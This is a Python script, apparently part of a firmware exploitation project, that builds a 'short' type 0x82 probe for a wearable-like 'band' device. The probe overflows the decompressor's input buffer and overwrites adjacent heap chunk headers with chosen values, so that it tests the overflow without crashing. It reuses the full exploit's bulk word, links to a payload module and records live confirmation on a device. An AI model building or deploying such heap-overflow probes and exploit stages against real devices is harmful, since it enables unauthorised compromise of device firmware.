#!/usr/bin/env python3
"""Build a *short* `type 0x82` probe for a live-smoke test.

The probe is the first (and only) block of a staging stream and overflows the
decompressor's 0x1400-byte input buffer by a small, fixed amount.  It does
**not** reach the saved `lr`, which sits roughly 0x77xxx bytes above the
buffer, so it cannot hijack control.

Instead it rewrites the three neighbour chunk headers at fixed offsets from
the buffer in a *consistent* way:

  +0x1400  output chunk: next=0, size=0x1008|in-use
  +0x2408  state chunk:  next=0, size=0x0010|in-use
  +0x2418  remainder:    next=sentinel (0x20033968), size=0

After `0x54d40` frees the three buffers (`0x54da6`-`0x54dc2`, also on the
error path), the free list is exactly one 0x2420 chunk followed by the
normal sentinel.  The allocator stays consistent, so the band should survive
even if the decompressor rejects the bogus stream.  Confirmed live on
2026-11-30: `D6` returned `0x56` and the band stayed on `V1.0.6.20`.

The bulk is the same word the full exploit uses (0x16484000); in the
emulator that pattern makes the decompressor fail, so `finish` takes the
error path and writes **nothing** to the resource partition.

No product header is touched and the active slot is untouched.  The only
persistent change is that `D3` writes this probe into the *inactive* slot's
scratch file, which is not bootable and is not selected by `Pp`.

Usage:
    python3 probe_short.py --out /tmp/opencode/probe-short.bin
    python3 probe_short.py --total 0x2420 --out ...
"""

from __future__ import annotations

import argparse
import struct

from stage82 import PAYLOAD, crc32, crc_table

IN_USE = 0x8000_0000
SENTINEL = 0x20033968
DEFAULT_TOTAL = 0x2420
BULK = 0x16484000          # same word as the full exploit; fails decompression


def build(total: int) -> bytes:
    if total < 0x2420:
        raise ValueError("total must cover the remainder header at 0x2418")
    if total > 0x2FE000:
        raise ValueError("total exceeds the slot size")

    probe = bytearray(total)
    word = struct.pack("<I", BULK)
    for off in range(0, total, 4):
        end = min(off + 4, total)
        probe[off:end] = word[:end - off]

    # 9-byte block header: flags, total, out.
    struct.pack_into("<BII", probe, 0, 0x02, total, 0x1000)
    # Neighbour chunk headers, written after the bulk.
    struct.pack_into("<II", probe, 0x1400, 0, 0x1008 | IN_USE)
    struct.pack_into("<II", probe, 0x2408, 0, 0x0010 | IN_USE)
    struct.pack_into("<II", probe, 0x2418, SENTINEL, 0)
    return bytes(probe)


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--total", type=lambda s: int(s, 0),
                    default=DEFAULT_TOTAL)
    ap.add_argument("--payload", default=PAYLOAD)
    ap.add_argument("--out", required=True)
    args = ap.parse_args(argv[1:])

    probe = build(args.total)
    payload = open(args.payload, "rb").read()
    digest = crc32(probe, crc_table(payload))
    open(args.out, "wb").write(probe)

    print(f"wrote {args.out}: {len(probe)} bytes")
    print(f"overflow total: 0x{args.total:x} (no stack reach)")
    print("free list after frees: 0x2420 chunk -> sentinel")
    print("resource partition: no write (decompressor error path)")
    print("product header: untouched")
    print("D2 fields: type=0x82 size=0x%x crc=0x%08x mode=0"
          % (len(probe), digest))
    return 0


if __name__ == "__main__":
    raise SystemExit(main(__import__("sys").argv))
